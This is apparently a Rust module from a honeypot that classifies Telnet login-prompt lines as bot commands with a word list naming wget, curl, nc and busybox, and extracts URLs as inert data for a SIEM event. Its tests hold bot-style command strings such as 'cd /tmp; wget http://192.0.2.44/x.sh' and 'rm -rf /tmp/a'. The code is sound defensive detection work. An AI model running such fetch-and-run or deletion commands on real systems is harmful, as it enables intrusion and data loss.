//! Command lines sent blind to a decoy (#103, agreed with the SIEM as field rev 1): which lines count as commands, and the URLs they name.
//!
//! Nothing here runs, resolves or fetches anything. The line is classified by a fixed word list and the URLs are
//! extracted as text, then both are recorded as inert data in a `command.attempt` event (ADR 0005).

use std::num::NonZeroU32;

use chimera_event::{
    CommandAttempt, CommandContext, LineHmac, MAX_COMMAND_LINE_BYTES, MAX_COMMAND_URL_BYTES,
    MAX_COMMAND_URLS,
};

use crate::capture::KeyedDigest;

/// Words that make a line a command (see [`is_command`]). Shell names, the words bots send to reach a shell, and
/// common download, file and recon tools. Matched case-insensitively, after any leading directory path.
pub const COMMAND_WORDS: &[&str] = &[
    "sh",
    "bash",
    "ash",
    "shell",
    "system",
    "enable",
    "linuxshell",
    "busybox",
    "wget",
    "curl",
    "tftp",
    "ftpget",
    "cd",
    "cat",
    "echo",
    "chmod",
    "rm",
    "cp",
    "mv",
    "dd",
    "ps",
    "kill",
    "uname",
    "nc",
    "ncat",
    "mount",
    "nohup",
    "history",
    "export",
    "ls",
    "id",
    "whoami",
    "pwd",
    "ping",
    "iptables",
    "crontab",
    "python",
    "python3",
    "perl",
];

/// Shell operators that, with a command word anywhere in the line, make it a command.
const OPERATORS: &[&str] = &[";", "&&", "||", "|", "$(", "`"];

/// URL schemes recorded (case-insensitive).
const SCHEMES: &[&str] = &["http://", "https://", "ftp://", "tftp://"];

fn is_word(token: &str) -> bool {
    let base = token.rsplit('/').next().unwrap_or(token);
    COMMAND_WORDS.iter().any(|w| base.eq_ignore_ascii_case(w))
}

/// Whether a line typed at a login prompt is a command: its first word is in [`COMMAND_WORDS`], or it contains a
/// shell operator and any of its words is.
pub fn is_command(line: &str) -> bool {
    let line = line.trim();
    let mut words = line.split(|c: char| c.is_whitespace() || ";&|`()$<>".contains(c));
    let first = line.split_whitespace().next().unwrap_or_default();
    if first.is_empty() {
        return false;
    }
    if is_word(first) {
        return true;
    }
    OPERATORS.iter().any(|op| line.contains(op)) && words.any(is_word)
}

/// Characters that end a URL in a shell line.
fn ends_url(c: char) -> bool {
    c.is_whitespace() || "'\";|&`()<>".contains(c)
}

/// Characters of a host or port (`[v6]`, `%` zone or escape, `_` as bots write it).
fn host_char(c: char) -> bool {
    c.is_ascii_alphanumeric() || "-._~%:[]".contains(c)
}

/// The next listed scheme at or after `at` that starts a word: the preceding character is not a letter, digit,
/// `+`, `-` or `.` (the characters of a longer scheme), so `sftp://` or `xhttp://` never match. Its position and
/// length.
fn next_scheme(line: &str, lower: &str, at: usize) -> Option<(usize, usize)> {
    SCHEMES
        .iter()
        .filter_map(|s| {
            let mut from = at;
            while let Some(i) = lower[from..].find(s) {
                let start = from + i;
                let boundary = line[..start]
                    .chars()
                    .next_back()
                    .is_none_or(|c| !(c.is_alphanumeric() || "+-.".contains(c)));
                if boundary {
                    return Some((start, s.len()));
                }
                from = start + 1;
            }
            None
        })
        .min_by_key(|(i, _)| *i)
}

/// Where the URL whose authority starts at `after` ends. User information may contain any character but `/`, `?`
/// and `#` (shell delimiters and spaces included, as bots send them), so the last `@` before the first of those is
/// the end of the user information when a host follows it; otherwise the URL ends at the first delimiter.
fn url_end(line: &str, after: usize) -> usize {
    let rest = &line[after..];
    let limit = rest.find(['/', '?', '#']).unwrap_or(rest.len());
    let delimited = |from: usize| line[from..].find(ends_url).map_or(line.len(), |i| from + i);
    if let Some(at) = rest[..limit].rfind('@') {
        let host_start = after + at + 1;
        let host_len = line[host_start..]
            .find(|c: char| !host_char(c))
            .unwrap_or(line.len() - host_start);
        let next = line[host_start + host_len..].chars().next();
        if next.is_none_or(|c| ends_url(c) || "/?#".contains(c)) {
            return delimited(host_start + host_len);
        }
    }
    delimited(after)
}

/// Every URL in `line`: its byte range and its scheme length.
fn scan(line: &str) -> Vec<(usize, usize, usize)> {
    let mut out = Vec::new();
    let lower = line.to_ascii_lowercase();
    let mut at = 0;
    while at < line.len() {
        let Some((start, scheme_len)) = next_scheme(line, &lower, at) else {
            break;
        };
        let end = url_end(line, start + scheme_len);
        at = end.max(start + scheme_len);
        out.push((start, end, scheme_len));
    }
    out
}

/// The URLs named in `line`, in order, as data only: user information, query and fragment removed, each cut to
/// [`MAX_COMMAND_URL_BYTES`], at most [`MAX_COMMAND_URLS`]. The flag is set when more were named.
pub fn urls(line: &str) -> (Vec<String>, bool) {
    let mut out: Vec<String> = scan(line)
        .into_iter()
        .filter_map(|(start, end, scheme_len)| clean(&line[start..end], scheme_len))
        .map(|mut u| {
            cut(&mut u, MAX_COMMAND_URL_BYTES);
            u
        })
        .collect();
    let more = out.len() > MAX_COMMAND_URLS;
    out.truncate(MAX_COMMAND_URLS);
    (out, more)
}

/// `line` with user information, query and fragment removed from every URL in it (agreed for rev 1, #103).
pub fn strip_urls(line: &str) -> String {
    let mut out = String::with_capacity(line.len());
    let mut at = 0;
    for (start, end, scheme_len) in scan(line) {
        out.push_str(&line[at..start]);
        out.push_str(&stripped(&line[start..end], scheme_len).0);
        at = end;
    }
    out.push_str(&line[at..]);
    out
}

/// Cut `s` to at most `max` bytes on a character boundary. Returns whether it was cut.
fn cut(s: &mut String, max: usize) -> bool {
    if s.len() <= max {
        return false;
    }
    let mut at = max;
    while !s.is_char_boundary(at) {
        at -= 1;
    }
    s.truncate(at);
    true
}

/// `scheme://host[:port]/path` with a lowercase scheme and no user information, query or fragment, and whether
/// the host is non-empty.
fn stripped(url: &str, scheme_len: usize) -> (String, bool) {
    let scheme = url[..scheme_len].to_ascii_lowercase();
    let rest = &url[scheme_len..];
    let rest = &rest[..rest.find(['?', '#']).unwrap_or(rest.len())];
    let (authority, path) = rest.split_at(rest.find('/').unwrap_or(rest.len()));
    let host = authority.rsplit_once('@').map_or(authority, |(_, h)| h);
    (format!("{scheme}{host}{path}"), !host.is_empty())
}

/// The cleaned URL ([`stripped`]), or `None` when there is no host.
fn clean(url: &str, scheme_len: usize) -> Option<String> {
    let (url, has_host) = stripped(url, scheme_len);
    has_host.then_some(url)
}

/// [`telnet_login_with_digest`] without a digest: the agreed rev 1 body.
pub fn telnet_login(bytes: &[u8], truncated: bool, command: NonZeroU32) -> Option<CommandAttempt> {
    telnet_login_with_digest(bytes, truncated, command, None)
}

/// The `command.attempt` body for a line typed at a Telnet login prompt, or `None` when the line is not a command.
/// `command` is the 1-based number of this command in the session; `truncated` is set when the decoy already cut the
/// line. `whole` is the number of bytes received for the line and their keyed hash (`telnet.command_digest`, field rev 2);
/// it is recorded only when the line ends up truncated, because otherwise the line itself is the whole artifact.
pub fn telnet_login_with_digest(
    bytes: &[u8],
    truncated: bool,
    command: NonZeroU32,
    whole: Option<(u64, KeyedDigest)>,
) -> Option<CommandAttempt> {
    let text = String::from_utf8_lossy(bytes);
    if !is_command(&text) {
        return None;
    }
    let mut line = strip_urls(&text);
    let cut_here = cut(&mut line, MAX_COMMAND_LINE_BYTES);
    let (urls, urls_truncated) = urls(&text);
    let truncated = truncated || cut_here;
    // Only a line that was cut has bytes that are not in the event; the digest stands in for them.
    let digest = whole
        .filter(|_| truncated)
        .and_then(|(bytes, digest)| Some((u32::try_from(bytes).ok()?, digest)))
        .filter(|(bytes, _)| usize::try_from(*bytes).is_ok_and(|b| b > line.len()));
    let (line_bytes, line_hmac) = match digest {
        Some((bytes, d)) => (
            Some(bytes),
            Some(LineHmac {
                hmac_sha256: d.hmac_sha256,
                key_id: d.key_id,
            }),
        ),
        None => (None, None),
    };
    Some(CommandAttempt {
        command,
        context: CommandContext::TelnetLogin,
        line,
        truncated,
        urls: (!urls.is_empty()).then_some(urls),
        urls_truncated,
        line_bytes,
        line_hmac,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn classifies_bot_lines_and_leaves_usernames_alone() {
        for line in [
            "enable",
            "system",
            "shell",
            "sh",
            "/bin/busybox ECCHI",
            "cd /tmp; wget http://192.0.2.44/x.sh",
            "cat /proc/cpuinfo",
            "WGET http://192.0.2.1/a",
            "x; rm -rf /tmp/a",
            "root && wget http://192.0.2.1/a",
        ] {
            assert!(is_command(line), "{line:?}");
        }
        for line in [
            "root",
            "admin",
            "user",
            "support",
            "guest",
            "",
            "   ",
            "shellfish",
            "ash-admin",
            "a;b",
        ] {
            assert!(!is_command(line), "{line:?}");
        }
    }

    #[test]
    fn urls_are_cleaned_bounded_and_never_more_than_eight() {
        let (u, more) =
            urls("wget http://u:p@192.0.2.1:8080/a/b?x=secret#f; curl -O HTTPS://example.com/c");
        assert_eq!(
            u,
            vec!["http://192.0.2.1:8080/a/b", "https://example.com/c"]
        );
        assert!(!more);
        let (u, more) = urls("tftp://198.51.100.9/z ftp:// ftp://@/ x");
        assert_eq!(u, vec!["tftp://198.51.100.9/z"]);
        assert!(!more);
        let many = (0..10)
            .map(|i| format!("http://192.0.2.{i}/a"))
            .collect::<Vec<_>>()
            .join(" ");
        let (u, more) = urls(&many);
        assert_eq!(u.len(), MAX_COMMAND_URLS);
        assert!(more);
        let long = format!("wget http://192.0.2.1/{}", "é".repeat(400));
        let (u, _) = urls(&long);
        assert!(u[0].len() <= MAX_COMMAND_URL_BYTES && u[0].starts_with("http://192.0.2.1/"));
    }

    fn n(i: u32) -> NonZeroU32 {
        NonZeroU32::new(i).unwrap()
    }

    #[test]
    fn bodies_are_bounded_and_carry_the_cleaned_line() {
        let b = telnet_login(b"cd /tmp; wget http://192.0.2.1/x", false, n(1)).unwrap();
        assert_eq!(b.context, CommandContext::TelnetLogin);
        assert_eq!(b.line, "cd /tmp; wget http://192.0.2.1/x");
        assert_eq!(b.urls, Some(vec!["http://192.0.2.1/x".to_owned()]));
        assert!(!b.truncated && !b.urls_truncated);
        b.check().unwrap();

        // Userinfo, query and fragment are removed inside the line too (agreed for rev 1).
        let b = telnet_login(
            b"wget http://u:p@192.0.2.1/a?k=v#f; curl ftp://x@/y?z; sh",
            false,
            n(2),
        )
        .unwrap();
        assert_eq!(b.line, "wget http://192.0.2.1/a; curl ftp:///y; sh");
        assert_eq!(b.urls, Some(vec!["http://192.0.2.1/a".to_owned()]));

        // Measured on the unescaped string, cut on a character boundary.
        let long = format!("echo {}", "\"é".repeat(600));
        let b = telnet_login(long.as_bytes(), false, n(3)).unwrap();
        assert!(b.truncated && b.line.len() <= MAX_COMMAND_LINE_BYTES && b.line.len() > 1020);
        b.check().unwrap();

        // No URLs: omitted, not empty. A line the decoy already cut stays truncated.
        let b = telnet_login(b"enable", true, n(4)).unwrap();
        assert_eq!(b.urls, None);
        assert!(b.truncated);
        let json = serde_json::to_string(&b).unwrap();
        assert!(!json.contains("urls") && !json.contains("false"), "{json}");

        assert!(telnet_login(b"root", false, n(1)).is_none());
        assert!(telnet_login(&[0xff, 0xfe], false, n(1)).is_none());
    }

    #[test]
    fn control_characters_are_escaped_in_json() {
        let b = telnet_login(b"echo \x1b[2J\x07 x", false, n(1)).unwrap();
        let json = serde_json::to_string(&b).unwrap();
        assert!(
            json.contains("\\u001b") && json.contains("\\u0007"),
            "{json}"
        );
        assert!(!json.bytes().any(|c| c < 0x20), "{json}");
    }

    #[test]
    fn the_keyed_hash_is_recorded_only_for_a_cut_line() {
        let one = NonZeroU32::MIN;
        // TEST-ONLY values: a label and a 64-digit hex string, not the output of any real key.
        let digest = || KeyedDigest {
            hmac_sha256: "ab".repeat(32),
            key_id: "test-only-k1".to_owned(),
        };
        // A line kept whole carries nothing extra even when a digest is offered.
        let whole =
            telnet_login_with_digest(b"wget http://192.0.2.1/x", false, one, Some((23, digest())))
                .unwrap();
        assert_eq!((whole.line_bytes, whole.line_hmac), (None, None));
        // A cut line carries the full length and the keyed hash, and passes the reader's check.
        let cut = telnet_login_with_digest(
            b"wget http://192.0.2.1/x",
            true,
            one,
            Some((5000, digest())),
        )
        .unwrap();
        assert_eq!(cut.line_bytes, Some(5000));
        let h = cut.line_hmac.as_ref().unwrap();
        assert_eq!(h.hmac_sha256, "ab".repeat(32));
        assert_eq!(h.key_id, "test-only-k1");
        cut.check().unwrap();
        // A length that does not exceed the kept line is dropped rather than written.
        let short =
            telnet_login_with_digest(b"wget http://192.0.2.1/x", true, one, Some((3, digest())))
                .unwrap();
        assert_eq!((short.line_bytes, short.line_hmac), (None, None));
        // The rev 1 entry point never writes them.
        let plain = telnet_login(b"wget http://192.0.2.1/x", true, one).unwrap();
        assert_eq!((plain.line_bytes, plain.line_hmac), (None, None));
    }
}
